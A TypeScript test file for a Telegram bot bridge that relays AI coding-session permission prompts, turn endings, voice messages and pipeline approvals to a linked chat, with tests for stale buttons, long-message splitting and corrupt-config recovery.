        session.permissions = [{ requestId: 'r1', who: 'JD', tool: 'Bash', detail: 'npm publish', canAlways: false }];
        await messengers.tick();
        const wait = fake.sent('sendMessage').find((each) => String(each.body.text).includes('npm publish'))!;
        const allow = (wait.body.reply_markup as { inline_keyboard: telegram.Button[][] }).inline_keyboard[0]![0]!.callback_data;
        assert.match(allow.split(':')[1]!, /^[\w-]{12}$/, 'not a counter that starts again at 1');
        const answers = () => fake.sent('answerCallbackQuery');

        fake.push({ callback_query: { id: 'old', data: 'p:1:allow', message: { message_id: wait.id!, chat: { id: 42 } } } });
        await until(() => answers().length === 1);
        assert.equal(answers()[0]!.body.text, st.messengers.expired, 'a button of before a restart');

        fake.push({ callback_query: { id: 'other', data: allow, message: { message_id: wait.id! + 50, chat: { id: 42 } } } });
        await until(() => answers().length === 2);
        assert.equal(answers()[1]!.body.text, st.messengers.expired, 'the id on another message');

        session.permissions = [{ requestId: 'r2', who: 'JD', tool: 'Bash', detail: 'npm install', canAlways: false }];
        fake.push({ callback_query: { id: 'stale', data: allow, message: { message_id: wait.id!, chat: { id: 42 } } } });
        await until(() => answers().length === 3);
        assert.equal(answers()[2]!.body.text, st.messengers.expired, 'its request is no longer the one waiting');
        assert.deepEqual(done, [], 'nothing answered');
      } finally {
        messengers.stop();
      }
    });

    it('says a trigger whose script runs first has started, and follows the session that comes after it', async () => {
      const run: TriggerRun = { id: 'run1', triggerId: 't1', at: 0, source: 'manual', outcome: 'script' };
      const trigger = { id: 't1', name: 'News', messengers: [], notifyDone: true } as unknown as Trigger;
      const { fake, session, messengers, link } = setup('messengers-script.json', { triggers: () => [trigger], fire: async () => run });
      try {
        session.state = 'closed';
        await link();
        fake.message('/run news');
        await until(() => fake.sent('sendMessage').some((each) => each.body.text === st.messengers.runStarted('News')));
        await messengers.tick();
        Object.assign(run, { outcome: 'started', sessionId: 's1' });
        session.state = 'work';
        await messengers.tick();
        session.state = 'wait';
        await messengers.tick();
        assert.ok(fake.sent('sendMessage').some((each) => String(each.body.text).includes('All good.')), 'its end is told, as for a session /run starts at once');
      } finally {
        messengers.stop();
      }
    });

    it('says why when a run it said had started fails after its script, and only then', async () => {
      const ends: [string, TriggerRun['outcome'], TriggerRun['outcome']][] = [
        ['failed', 'script', 'failed'], ['seat', 'seat', 'failed'], ['nothing', 'script', 'skipped'], ['stopped', 'script', 'cancelled'],
      ];
      for (const [name, before, outcome] of ends) {
        const run: TriggerRun = { id: 'run1', triggerId: 't1', at: 0, source: 'manual', outcome: before };
        const trigger = { id: 't1', name: 'News', messengers: [], notifyDone: true } as unknown as Trigger;
        const { fake, messengers, link } = setup(`messengers-script-${name}.json`, { triggers: () => [trigger], fire: async () => run });
        const told = () => fake.sent('sendMessage').map((each) => String(each.body.text)).filter((text) => text.startsWith('News'));
        try {
          await link();
          fake.message('/run news');
          await until(() => told().length === 1);
          assert.deepEqual(told(), [st.messengers.runStarted('News')], name);
          Object.assign(run, { outcome, error: 'boom' });
          await messengers.tick();
          await messengers.tick();
          assert.deepEqual(told().slice(1), outcome === 'failed' ? [st.messengers.runFailed('News', 'boom')] : [], name);
        } finally {
          messengers.stop();
        }
      }
    });

    it('follows a session it passed a message to until the end of the turn that takes it, Remote Control on or not', async () => {
      const { fake, done, session, messengers, link, log } = setup('messengers-awaited.json');
      try {
        await link();
        session.remoteSession = 'cse_1';
        log({ k: 'end', ok: true, text: 'before', ms: 1 });
        messengers.awaitReply(messengers.list()[0]!.id, 's1');
        const told = () => fake.sent('sendMessage').filter((each) => String(each.body.text).includes('All good.')).length;
        await messengers.tick();
        session.state = 'work';
        log({ k: 'end', ok: true, text: 'a turn under way', ms: 1 });
        await messengers.tick();
        assert.equal(told(), 0, 'the turn under way when it was sent is not its answer');
        log({ k: 'start', text: 'go on' });
        await messengers.tick();
        log({ k: 'end', ok: true, text: 'All good.', ms: 1 });
        session.state = 'wait';
        await messengers.tick();
        assert.equal(told(), 1);
        session.state = 'work';
        await messengers.tick();
        log({ k: 'start', text: 'from the Claude app' });
        log({ k: 'end', ok: true, text: 'All good.', ms: 1 });
        session.state = 'wait';
        await messengers.tick();
        assert.equal(told(), 1, 'followed for that turn only');
        assert.deepEqual(done, []);
      } finally {
        messengers.stop();
      }
    });

    it('leaves alone a session it was told to unfollow, though a message was passed to it, until told to follow it again', async () => {
      const { fake, session, messengers, link, log } = setup('messengers-awaited-unfollow.json');
      const said = (part: string) => fake.sent('sendMessage').some((each) => String(each.body.text).includes(part));
      const turn = async () => {
        messengers.awaitReply(messengers.list()[0]!.id, 's1');
        session.state = 'work';
        log({ k: 'start', text: 'go on' });
        await messengers.tick();
        log({ k: 'end', ok: true, text: 'All good.', ms: 1 });
        session.state = 'wait';
        await messengers.tick();
      };
      try {
        await link();
        fake.message('/unfollow jd');
        await until(() => said(st.messengers.unfollowed('JD')));
        await messengers.tick();
        await turn();
        assert.ok(!said('All good.'), '/unfollow wins');
        fake.message('/follow jd');
        await until(() => said(st.messengers.following('JD')));
        await turn();
        assert.ok(said('All good.'));
      } finally {
        messengers.stop();
      }
    });

    it('tells the answer once to a session whose ends it tells anyway', async () => {
      const { fake, session, messengers, link, log } = setup('messengers-awaited-once.json');
      try {
        await link(true);
        const told = () => fake.sent('sendMessage').filter((each) => String(each.body.text).includes('All good.')).length;
        await messengers.tick();
        messengers.awaitReply(messengers.list()[0]!.id, 's1');
        session.state = 'work';
        log({ k: 'start', text: 'go on' });
        await messengers.tick();
        log({ k: 'end', ok: true, text: 'All good.', ms: 1 });
        await messengers.tick();
        session.state = 'wait';
        await messengers.tick();
        assert.equal(told(), 1);
      } finally {
        messengers.stop();
      }
    });

    it('cuts a long end of turn into several messages, and sends a very long one as a file', async () => {
      const paragraph = 'x'.repeat(3000);
      let said = `${paragraph}\n\n${paragraph}`;
      const sendText: string[] = [];
      const { fake, session, messengers, link } = setup('messengers-long.json', { lastWords: () => said });
      fake.api.sendText = async (_token, _chat, name, text) => { sendText.push(`${name} ${text.length}`); return { message_id: 999, chat: { id: 42 } }; };
      const finish = async () => {
        session.state = 'work';
        await messengers.tick();
        session.state = 'wait';
        await messengers.tick();
      };
      try {
        await link(true);
        await messengers.tick();
        const before = fake.sent('sendMessage').length;
        await finish();
        const parts = fake.sent('sendMessage').slice(before).map((each) => String(each.body.text));
        assert.equal(parts.length, 2);
        assert.ok(parts.every((part) => part.length <= telegram.MAX_TEXT && !part.endsWith('…')));
        assert.equal(parts.map((part) => part.replace(/^\d\/2\n/, '')).join(''), st.messengers.done('JD', said), 'nothing lost');

        said = Array.from({ length: 10 }, () => paragraph).join('\n\n');
        await finish();
        assert.equal(sendText.length, 1);
        assert.ok(String(fake.sent('sendMessage').at(-1)!.body.text).endsWith(st.messengers.continuedInFile));
      } finally {
        messengers.stop();
      }
    });

    it('logs a message Telegram refused', async () => {
      const { fake, logged, messengers, link } = setup('messengers-logged.json');
      try {
        await link();
        fake.failing.add('sendMessage');
        await messengers.test(messengers.list()[0]!.id);
        assert.ok(logged.includes('messengers: cannot send'));
      } finally {
        messengers.stop();
      }
    });

    it('answers the buttons while its agent thinks', async () => {
      let release = () => {};
      const thinking = new Promise<void>((resolve) => { release = resolve; });
      const { fake, done, session, messengers, link } = setup('messengers-busy.json', {
        agent: async () => { await thinking; return { text: 'done thinking', conversation: null }; },
      });
      try {
        await link(true);
        session.state = 'perm';
        session.permissions = [{ requestId: 'r1', who: 'JD', tool: 'Bash', detail: 'npm publish', canAlways: false }];
        await messengers.tick();
        fake.message('il en est où JD ?');
        await until(() => fake.sent('sendChatAction').length === 1);
        const wait = fake.sent('sendMessage').find((each) => String(each.body.text).includes('npm publish'))!;
        const allow = (wait.body.reply_markup as { inline_keyboard: telegram.Button[][] }).inline_keyboard[0]![0]!.callback_data;
        fake.push({ callback_query: { id: 'cb', data: allow, message: { message_id: wait.id!, chat: { id: 42 } } } });
        await until(() => done.includes('answer s1 r1 allow'));
        assert.ok(!fake.sent('sendMessage').some((each) => each.body.text === 'done thinking'), 'answered before the agent');
        release();
        await until(() => fake.sent('sendMessage').some((each) => each.body.text === 'done thinking'));
      } finally {
        release();
        messengers.stop();
      }
    });
  });
});

describe('the bot of December, smarter', () => {
  const setup = (file: string, overrides: Partial<MessengersDeps> = {}) => {
    const fake = fakeTelegram();
    const done: string[] = [];
    const asked: { text: string; conversation: string | null }[] = [];
    let now = Date.UTC(2026, 11, 2, 7, 5);
    const session = { id: 's1', name: 'JD', cwd: '/work/pilou', state: 'work', stateSince: 0, permissions: [] as PermissionPrompt[], remoteSession: 'cse_1' } as unknown as SessionInfo;
    const messengers = new Messengers({
      file: path.join(base, file), api: fake.api,
      sessions: () => [session], events: () => [], lastWords: () => 'All good.', triggers: () => [],
      answer: () => {}, reply: () => {}, send: (id, text) => done.push(`send ${id} ${text}`), interrupt: () => {}, remote: () => {},
      fire: async () => { throw new Error('unused'); }, startSession: async () => session, folders: () => ['/work/pilou', '/work/sova'],
      saveUpload: (name) => name, attachment: () => null,
      agent: async (_bot, text, conversation) => { asked.push({ text, conversation }); return { text: 'ok', conversation: conversation ?? `c${asked.length}` }; },
      giveSecrets: () => [], onChange: () => {}, log: () => {}, now: () => now, timeZone: () => 'Asia/Bangkok',
      ...overrides,
    });
    const link = async (allSessions = false) => {
      messengers.save(undefined, { name: 'Phone', token: TOKEN, allSessions, model: '' });
      fake.message(`/start ${messengers.list()[0]!.linkCode}`);
      await until(() => messengers.list()[0]!.linked);
    };
    const later = (ms: number) => { now += ms; };
    return { fake, done, asked, session, messengers, link, later };
  };

  it('writes a plain text for the external program, and a reply to it reaches no session', async () => {
    const { fake, done, asked, messengers, link } = setup('messengers-notify-plain.json');
    try {
      await link();
      const bot = messengers.list()[0]!.id;
      await messengers.notify(bot, null, 'Deploy finished');
      const note = fake.sent('sendMessage').find((each) => each.body.text === 'Deploy finished')!;
      fake.message('thanks', { reply_to_message: { message_id: note.id! } });
      await until(() => asked.length === 1);
      assert.deepEqual(done, [], 'no session got the reply');
      assert.equal(asked[0]!.text.includes('thanks'), true, 'it went to the bot\'s own agent');
      await assert.rejects(messengers.notify(bot, 'gone', 'x'), 'a named session that is gone is still refused');
    } finally {
      messengers.stop();
    }
  });

  it('asks Claude’s limit question once per bot, with a button per choice that answers it for every session', async () => {
    let open: LimitQuestion[] = [{ id: 'q1', account: '', direction: 'away', resetsAt: null, sessions: ['s1', 's2'] }];
    const answers: string[] = [];
    const { fake, messengers, link } = setup('messengers-limit.json', {
      limitQuestions: () => open,
      limitWords: () => ({ title: 'Claude a atteint sa limite', body: '2 sessions arrêtées. Continuer avec Codex ?' }),
      limitOptions: () => [{ text: 'Codex', choice: 'codex' }, { text: 'Attendre', choice: 'wait' }],
      limitAnswer: (id, choice) => { answers.push(`${id} ${choice}`); return true; },
    });
    try {
      await link();
      await messengers.tick();
      await messengers.tick();
      const asked = fake.sent('sendMessage').filter((each) => String(each.body.text).includes('2 sessions'));
      assert.equal(asked.length, 1, 'sent once');
      const buttons = (asked[0]!.body.reply_markup as { inline_keyboard: telegram.Button[][] }).inline_keyboard.flat();
      assert.deepEqual(buttons.map((button) => button.text), ['Codex', 'Attendre']);
      fake.push({ callback_query: { id: 'cb1', data: buttons[0]!.callback_data, message: { message_id: asked[0]!.id!, chat: { id: 42 } } } });
      await until(() => answers.length === 1);
      assert.deepEqual(answers, ['q1 codex']);
      open = [];
      await messengers.tick();
      await until(() => fake.sent('editMessageText').length >= 1);
    } finally {
      messengers.stop();
    }
  });

  it('gives its agent the local time, the open sessions, the project folders and the message replied to', async () => {
    const { fake, asked, messengers, link } = setup('messengers-context.json');
    try {
      await link();
      fake.message('relance-la', { reply_to_message: { message_id: 7, text: 'Sova a fini <script>' } });
      await until(() => asked.length === 1);
      const text = asked[0]!.text;
      assert.ok(text.startsWith('<context>'), text);
      assert.match(text, /14:05 \(Asia\/Bangkok\)/, 'local time, never UTC');
      assert.ok(text.includes('- JD · /work/pilou · au travail · RC'));
      assert.ok(text.includes('- /work/sova'));
      assert.ok(text.includes('Sova a fini  script'), 'the quote cannot close the block');
      assert.ok(text.endsWith('</context>\n\nrelance-la'));
    } finally {
      messengers.stop();
    }
  });

  it('starts a new conversation after two hours without a message', async () => {
    const { fake, asked, messengers, link, later } = setup('messengers-idle.json');
    try {
      await link();
      fake.message('un');
      await until(() => asked.length === 1);
      later(60 * 60 * 1000);
      fake.message('deux');
      await until(() => asked.length === 2);
      later(2 * 60 * 60 * 1000 + 1);
      fake.message('trois');
      await until(() => asked.length === 3);
      assert.deepEqual(asked.map((each) => each.conversation), [null, 'c1', null]);
    } finally {
      messengers.stop();
    }
  });

  it('mutes a session: what it waits for still comes, its end no longer does', async () => {
    const { fake, session, messengers, link } = setup('messengers-mute.json');
    try {
      await link(true);
      const said = (part: string) => fake.sent('sendMessage').some((each) => String(each.body.text).includes(part));
      fake.message('/mute jd');
      await until(() => said(st.messengers.muted('JD')));
      await messengers.tick();
      session.state = 'perm';
      session.permissions = [{ requestId: 'r1', who: 'JD', tool: 'Bash', detail: 'npm publish', canAlways: false }];
      await messengers.tick();
      assert.ok(said('npm publish'));
      session.permissions = [];
      session.state = 'wait';
      await messengers.tick();
      assert.ok(!said('All good.'));
    } finally {
      messengers.stop();
    }
  });

  it('writes what a session notifies, and sends the reply back to that session', async () => {
    const { fake, done, messengers, link } = setup('messengers-notify.json');
    try {
      await link();
      await messengers.notify(messengers.list()[0]!.id, 's1', 'Quelle branche ?');
      const note = fake.sent('sendMessage').find((each) => each.body.text === 'JD : Quelle branche ?')!;
      fake.message('main', { reply_to_message: { message_id: note.id! } });
      await until(() => done.includes('send s1 main'));
      fake.failing.add('sendMessage');
      await assert.rejects(messengers.notify(messengers.list()[0]!.id, 's1', 'encore'));
    } finally {
      messengers.stop();
    }
  });

  it('runs its agent on its own short prompt, without the built-in tools', () => {
    const args = buildAgentArgs({ mcpUrl: 'http://127.0.0.1:1/mcp/messenger/b/k', model: '', conversation: 'c', resume: false, hidden: [], text: 'hi' });
    assert.ok(!args.includes('--append-system-prompt') && !args.includes('--tools'));
    assert.equal(args[args.indexOf('--system-prompt') + 1], st.messengers.agentPrompt);
    assert.ok(st.messengers.agentPrompt.length < 3000);
    const denied = args[args.indexOf('--disallowedTools') + 1]!.split(',');
    assert.ok(['Bash', 'Read', 'Write', 'WebSearch', 'Task'].every((name) => denied.includes(name)));
  });
});

describe('voice messages sent to the bot', () => {
  const setup = (file: string, transcribe: MessengersDeps['transcribe']) => {
    const fake = fakeTelegram();
    const done: string[] = [];
    const asked: string[] = [];
    const session = { id: 's1', name: 'JD', cwd: '/work/pilou', state: 'wait', stateSince: 0, permissions: [] } as unknown as SessionInfo;
    const messengers = new Messengers({
      file: path.join(base, file), api: fake.api,
      sessions: () => [session], events: () => [], lastWords: () => '', triggers: () => [],
      answer: () => {}, reply: () => {}, send: (id, text, files) => done.push(`send ${id} ${text} ${files.join(',')}`), interrupt: () => {}, remote: () => {},
      fire: async () => { throw new Error('unused'); }, startSession: async () => session, folders: () => [], saveUpload: (name) => name, attachment: () => null,
      agent: async (_bot, text) => { asked.push(text); return { text: 'ok', conversation: null }; },
      giveSecrets: () => [], onChange: () => {}, log: () => {}, transcribe,
    });
    const link = async () => {
      messengers.save(undefined, { name: 'Phone', token: TOKEN, allSessions: false, model: '' });
      fake.message(`/start ${messengers.list()[0]!.linkCode}`);
      await until(() => messengers.list()[0]!.linked);
    };
    const voice = (extra: Partial<telegram.TelegramMessage> = {}) => fake.message('', { text: undefined, voice: { file_id: 'v1' }, ...extra });
    const said = (text: string) => fake.sent('sendMessage').some((each) => each.body.text === text);
    return { fake, done, asked, messengers, link, voice, said };
  };

  it('hears a voice message, says what it heard, and treats it as words', async () => {
    const { asked, messengers, link, voice, said } = setup('messengers-voice.json', async (_bytes, locale) => `bonjour (${locale})`);
    try {
      await link();
      voice();
      await until(() => asked.length === 1);
      assert.ok(said('🎤 bonjour (fr-FR)'));
      assert.ok(asked[0]!.endsWith('bonjour (fr-FR)'), 'not a file');
    } finally {
      messengers.stop();
    }
  });

  it('passes a voice reply to the session of the message replied to, as text', async () => {
    const { fake, done, messengers, link, voice } = setup('messengers-voice-reply.json', async () => 'mets main');
    try {
      await link();
      await messengers.notify(messengers.list()[0]!.id, 's1', 'Quelle branche ?');
      const note = fake.sent('sendMessage').find((each) => each.body.text === 'JD : Quelle branche ?')!;
      voice({ reply_to_message: { message_id: note.id! } });
      await until(() => done.length === 1);
      assert.deepEqual(done, ['send s1 mets main ']);
    } finally {
      messengers.stop();
    }
  });

  it('says how to get voice messages when yap or ffmpeg is missing', async () => {
    const { asked, messengers, link, voice, said } = setup('messengers-voice-missing.json', async () => { throw new VoiceUnavailable(['yap']); });
    try {
      await link();
      voice();
      await until(() => said(st.messengers.voiceUnavailable(['yap'])));
      assert.match(st.messengers.voiceUnavailable(['yap']), /brew install yap/);
      assert.deepEqual(asked, []);
    } finally {
      messengers.stop();
    }
  });
});

describe('a pipeline member\'s go from the chat', () => {
  it('asks with Go and No buttons, keeps the words replied to it, and gives them with the answer once', async () => {
    const fake = fakeTelegram();
    const given: string[] = [];
    const messengers = new Messengers({
      file: path.join(base, 'messengers-go.json'), api: fake.api,
      sessions: () => [], events: () => [], lastWords: () => '', triggers: () => [],
      answer: () => {}, reply: () => {}, send: () => {}, interrupt: () => {}, remote: () => {},
      fire: async () => { throw new Error('none'); }, startSession: async () => { throw new Error('none'); }, folders: () => [], saveUpload: (name) => name, attachment: () => null,
      agent: async (_bot, text) => ({ text, conversation: null }), giveSecrets: () => [], onChange: () => {}, log: () => {},
      teamGo: async (runId, memberId, go, words) => { given.push(`${runId} ${memberId} ${go} ${words}`); return true; },
    });
    try {
      messengers.save(undefined, { name: 'Phone', token: TOKEN, allSessions: true, model: '' });
      fake.message(`/start ${messengers.list()[0]!.linkCode}`);
      await until(() => messengers.list()[0]!.linked);
      await messengers.askGo('run1', 'm4', 'App: Lina waits for your go to start.');
      const ask = fake.sent('sendMessage').find((each) => String(each.body.text).includes('Lina'))!;
      const buttons = (ask.body.reply_markup as { inline_keyboard: telegram.Button[][] }).inline_keyboard[0]!;
      assert.equal(buttons.length, 2);
      fake.message('ok, the mockups only', { reply_to_message: { message_id: ask.id! } });
      await until(() => fake.sent('sendMessage').some((each) => each.body.text === telegram.formatted(st.messengers.go.noted).text));
      fake.push({ callback_query: { id: 'cb1', data: buttons[0]!.callback_data, message: { message_id: ask.id!, chat: { id: 42 } } } });
      await until(() => fake.sent('editMessageText').length === 1);
      assert.deepEqual(given, ['run1 m4 true ok, the mockups only']);
      // a second press, Go or No, is too late
      fake.push({ callback_query: { id: 'cb2', data: buttons[1]!.callback_data, message: { message_id: ask.id!, chat: { id: 42 } } } });
      await until(() => fake.sent('answerCallbackQuery').length === 2);
      assert.equal(given.length, 1);
    } finally {
      messengers.stop();
    }
  });
});

describe('a pipeline that names the user', () => {
  it('sends the message of its turn to the linked chats once, and a reply to it goes back to that agent', async () => {
    const fake = fakeTelegram();
    const now = Date.now();
    const team = { runId: 'r', teamId: 't', name: 'Docs team', member: 'm1' };
    const agent = { id: 'dev', name: 'Developer 3', cwd: '/work/app', state: 'work', stateSince: now, createdAt: now + 60_000, permissions: [], subagents: [], turns: 1, lastSeq: 4, team, lastMessage: '@Sam the plan needs your yes on the API change' } as unknown as SessionInfo;
    const plain = { ...agent, id: 'mine', name: 'Mine', team: undefined, lastMessage: '@Sam hello' } as unknown as SessionInfo;
    const before = { ...agent, id: 'old', name: 'Old', createdAt: now - 60_000, state: 'wait', lastMessage: '@Sam from before the start' } as unknown as SessionInfo;
    const passed: { id: string; text: string }[] = [];
    const messengers = new Messengers({
      file: path.join(base, 'messengers-mentions.json'), api: fake.api,
      sessions: () => [agent, plain, before], events: () => [], lastWords: () => '', triggers: () => [], user: () => 'Sam',
      answer: () => {}, reply: () => {}, send: (id, text) => { passed.push({ id, text }); }, interrupt: () => {}, remote: () => {}, fire: async () => { throw new Error('unused'); },
      startSession: async () => agent, folders: () => ['/work/app'], saveUpload: (name) => name, attachment: () => null,
      agent: async () => ({ text: '', conversation: null }), giveSecrets: () => [], onChange: () => {}, log: () => {},
    });
    const mentions = () => fake.sent('sendMessage').filter((each) => JSON.stringify(each.body).includes('Docs team · Developer 3'));
    try {
      messengers.save(undefined, { name: 'Phone', token: TOKEN, allSessions: false, model: '' });
      fake.message(`/start ${messengers.list()[0]!.linkCode}`);
      await until(() => messengers.list()[0]!.linked);

      await messengers.tick();
      assert.equal(mentions().length, 0, 'nothing while the agent works, nor from before the start, nor from a session of no pipeline');
      agent.state = 'wait';
      agent.lastSeq = 5;
      await messengers.tick();
      await messengers.tick();
      assert.equal(mentions().length, 1, 'once');
      const told = JSON.stringify(mentions()[0]!.body);
      assert.match(told, /Docs team/);
      assert.match(told, /Developer 3/);
      assert.match(told, /the plan needs your yes/);

      agent.lastSeq = 6;
      agent.lastMessage = 'Done, handed to QA.';
      await messengers.tick();
      assert.equal(mentions().length, 1, 'a turn that does not name the user is not sent');

      fake.message('Yes, go with it', { reply_to_message: { message_id: mentions()[0]!.id!, chat: { id: 42 } } as never });
      await until(() => passed.length > 0);
      assert.equal(passed[0]!.id, 'dev');
    } finally {
      messengers.stop();
    }
  });
});

describe('the bots when something goes wrong', () => {
  const deps = (file: string, api: typeof telegram, sessions: () => SessionInfo[] = () => [], extra: Partial<MessengersDeps> = {}): MessengersDeps => ({
    file: path.join(base, file), api,
    sessions, events: () => [], lastWords: () => '', triggers: () => [],
    answer: () => {}, reply: () => {}, send: () => {}, interrupt: () => {}, remote: () => {}, fire: async () => { throw new Error('unused'); },
    startSession: async () => { throw new Error('unused'); }, folders: () => [], saveUpload: (name) => name, attachment: () => null,
    agent: async () => ({ text: 'ok', conversation: null }), giveSecrets: () => [], onChange: () => {}, log: () => {}, ...extra,
  });

  it('links the chat and takes the new model of a bot changed without a new token', async () => {
    const fake = fakeTelegram();
    const asked: string[] = [];
    const messengers = new Messengers(deps('messengers-renamed.json', fake.api, () => [], { agent: async (bot) => { asked.push(bot.model); return { text: 'ok', conversation: null }; } }));
    try {
      messengers.save(undefined, { name: 'Phone', token: TOKEN, allSessions: false, model: '' });
      const { id, linkCode } = messengers.list()[0]!;
      assert.equal(messengers.save(id, { name: 'Pocket', allSessions: false, model: 'opus' }), true);
      fake.message(`/start ${linkCode}`);
      await until(() => messengers.list()[0]!.linked);
      fake.message('il en est où JD ?');
      await until(() => asked.length === 1);
      assert.deepEqual(asked, ['opus']);
      assert.equal(messengers.list()[0]!.name, 'Pocket');
    } finally {
      messengers.stop();
    }
  });

  it('keeps telling the other bots when one chat refuses its messages, and says so in Settings', async () => {
    const blocked = fakeTelegram();
    const open = fakeTelegram();
    const OTHER = `654321:${'b'.repeat(35)}`;
    let refusing = false;
    const api: typeof telegram = {
      ...telegram,
      call: (async (token: string, method: string, body?: Record<string, unknown>, signal?: AbortSignal) => {
        if (token === TOKEN && refusing && method === 'sendMessage') throw new telegram.TelegramError(403, 'Forbidden: bot was blocked by the user');
        return (token === TOKEN ? blocked : open).api.call(token, method, body, signal);
      }) as typeof telegram.call,
    };
    const session = { id: 's1', name: 'JD', cwd: '/work/pilou', state: 'perm', stateSince: 0, permissions: [{ requestId: 'r1', who: 'JD', tool: 'Bash', detail: 'git push', canAlways: false }] } as unknown as SessionInfo;
    const messengers = new Messengers(deps('messengers-blocked.json', api, () => [session]));
    try {
      messengers.save(undefined, { name: 'A', token: TOKEN, allSessions: true, model: '' });
      messengers.save(undefined, { name: 'B', token: OTHER, allSessions: true, model: '' });
      const [first, second] = messengers.list();
      blocked.message(`/start ${first!.linkCode}`);
      open.message(`/start ${second!.linkCode}`);
      await until(() => messengers.list().every((bot) => bot.linked));
      refusing = true;
      await messengers.tick();
      assert.ok(open.sent('sendMessage').some((each) => String(each.body.text).includes('git push')), 'the second bot is told');
      assert.equal(messengers.list()[0]!.problem, 'chat');
      assert.equal(messengers.list()[1]!.problem, null);
      messengers.relink(first!.id);
      assert.equal(messengers.list()[0]!.problem, null, 'another phone can be linked: the new code is shown');
      assert.ok(messengers.list()[0]!.linkCode);
    } finally {
      messengers.stop();
    }
  });

  it('answers a button while a voice message is still being heard', async () => {
    const fake = fakeTelegram();
    const answered: string[] = [];
    let heard: (text: string) => void = () => {};
    const session = { id: 's1', name: 'JD', cwd: '/work/pilou', state: 'perm', stateSince: 0, permissions: [{ requestId: 'r1', who: 'JD', tool: 'Bash', detail: 'git push', canAlways: false }] } as unknown as SessionInfo;
    const messengers = new Messengers(deps('messengers-busy-voice.json', fake.api, () => [session], {
      answer: (id, requestId, decision) => answered.push(`${id} ${requestId} ${decision}`),
      transcribe: () => new Promise<string>((resolve) => { heard = resolve; }),
    }));
    try {
      messengers.save(undefined, { name: 'Phone', token: TOKEN, allSessions: true, model: '' });
      fake.message(`/start ${messengers.list()[0]!.linkCode}`);
      await until(() => messengers.list()[0]!.linked);
      await messengers.tick();
      const wait = fake.sent('sendMessage').find((each) => String(each.body.text).includes('git push'))!;
      const allow = (wait.body.reply_markup as { inline_keyboard: telegram.Button[][] }).inline_keyboard[0]![0]!;
      fake.message('', { text: undefined, voice: { file_id: 'v1' } });
      await new Promise((resolve) => setTimeout(resolve, 20));
      fake.push({ callback_query: { id: 'cb1', data: allow.callback_data, message: { message_id: wait.id!, chat: { id: 42 } } } });
      await until(() => answered.length === 1);
      assert.deepEqual(answered, ['s1 r1 allow']);
      heard('bonjour');
    } finally {
      messengers.stop();
    }
  });

  it('moves an unreadable messengers.json aside rather than writing over it', () => {
    const file = path.join(base, 'messengers-corrupt.json');
    writeFileSync(file, '[{"id": "abcdef0123456789", "token": "12');
    const logged: string[] = [];
    const messengers = new Messengers(deps('messengers-corrupt.json', fakeTelegram().api, () => [], { log: (message) => logged.push(message) }));
    try {
      assert.deepEqual(messengers.list(), []);
      const aside = readdirSync(base).filter((name) => name.startsWith('messengers-corrupt.json.corrupt-'));
      assert.equal(aside.length, 1);
      assert.equal(readFileSync(path.join(base, aside[0]!), 'utf8'), '[{"id": "abcdef0123456789", "token": "12');
      assert.ok(logged.some((message) => message.includes(aside[0]!)));
      messengers.save(undefined, { name: 'Phone', token: TOKEN, allSessions: false, model: '' });
      assert.equal((JSON.parse(readFileSync(file, 'utf8')) as unknown[]).length, 1);
      assert.deepEqual(readdirSync(base).filter((name) => name.startsWith('messengers-corrupt.json') && name.endsWith('.tmp')), [], 'written through a temporary file, renamed');
    } finally {
      messengers.stop();
    }
  });
});

describe('the agent of the bots when Atrium stops', () => {
  it('stops the claude -p still answering', { skip: process.platform === 'win32' }, async () => {
    const idle = ((_file: string, _args: readonly string[], options: SpawnOptions) => spawn(process.execPath, ['-e', 'setTimeout(() => {}, 5000)'], options)) as typeof spawn;
    const agent = createMessengerAgent({ path: path.join(base, 'no-claude'), version: '0' }, process.env, { folder: path.join(base, 'agent'), mcpUrl: () => 'http://127.0.0.1:1/mcp', hidden: [], failed: 'failed', spawn: idle });
    const answer = agent({ id: 'b1', model: '' }, 'hello', null);
    await new Promise((resolve) => setTimeout(resolve, 100));
    agent.stop();
    const outcome = await Promise.race([answer, new Promise((resolve) => setTimeout(() => resolve('still running'), 3000))]);
    assert.deepEqual(outcome, { text: 'failed', conversation: null });
  });
});

describe('long messages, sent whole and in turn', () => {
  /** A linked bot following the session `s1`, its sends so far forgotten. */
  const linked = async (file: string, { gap = 0, chat = 42, overrides = {} as Partial<MessengersDeps> } = {}) => {
    const fake = fakeTelegram(gap);
    const done: string[] = [];
    const session = { id: 's1', name: 'JD', cwd: '/work/pilou', state: 'work', stateSince: 0, permissions: [] as PermissionPrompt[] } as unknown as SessionInfo;
    const messengers = new Messengers({
      file: path.join(base, file), api: fake.api,
      sessions: () => [session], events: () => [], lastWords: () => '', triggers: () => [],
      answer: () => {}, reply: () => {}, send: (id, text) => done.push(`send ${id} ${text}`), interrupt: () => {}, remote: () => {},
      fire: async () => { throw new Error('unused'); }, startSession: async () => session, folders: () => [],
      saveUpload: (name) => name, attachment: () => null,
      agent: async () => ({ text: '', conversation: null }), giveSecrets: () => [], onChange: () => {}, log: () => {},
      ...overrides,
    });
    messengers.save(undefined, { name: 'Phone', token: TOKEN, allSessions: true, model: '' });
    fake.message(`/start ${messengers.list()[0]!.linkCode}`, { chat: { id: chat } });
    await until(() => fake.sent('sendMessage').length === 1);
    fake.calls.length = 0;
    const texts = () => fake.sent('sendMessage').map((each) => String(each.body.text));
    return { fake, done, session, messengers, texts, bot: messengers.list()[0]!.id };
  };
  /** Words of no two alike, so that a lost or doubled one shows. */
  const long = (length: number, word = 'w') => Array.from({ length: length / 4 }, (_, index) => `${word}${index}`).join(' ').slice(0, length);
  const joined = (messages: string[]) => messages.map((text) => text.replace(/^\d+\/\d+\n/, '')).join('');
  const numbers = (messages: string[]) => messages.map((text) => text.split('\n')[0]);

  it('sends a long last answer as numbered messages, a reply to any reaching its session', async () => {
    const answer = long(9000);
    const { fake, done, session, messengers, texts } = await linked('long-done.json', { overrides: { lastWords: () => answer } });
    try {
      await messengers.tick();
      session.state = 'wait';
      await messengers.tick();
      assert.deepEqual(numbers(texts()), ['1/3', '2/3', '3/3']);
      assert.equal(joined(texts()), st.messengers.done('JD', answer));
      fake.message('go on', { reply_to_message: { message_id: fake.sent('sendMessage')[1]!.id! } });
      await until(() => done.includes('send s1 go on'));
    } finally {
      messengers.stop();
    }
  });

  it('sends what a session notifies whole, and past 8 messages as a file', async () => {
    const { fake, done, messengers, texts, bot } = await linked('long-notify.json');
    try {
      await messengers.notify(bot, 's1', long(25_000));
      assert.equal(texts().length, 7);
      assert.equal(joined(texts()), `JD : ${long(25_000)}`);

      fake.calls.length = 0;
